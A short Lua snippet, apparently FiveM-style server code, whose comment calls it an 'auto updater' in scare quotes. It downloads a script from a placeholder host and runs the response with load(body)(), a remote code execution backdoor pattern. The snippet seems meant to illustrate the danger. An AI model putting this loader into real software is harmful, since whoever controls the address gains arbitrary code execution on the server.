-- "Auto updater" that runs whatever the address answers.
PerformHttpRequest('https://updates.example.invalid/core.lua', function(status, body)
    if status == 200 then
        load(body)()
    end
end, 'GET')
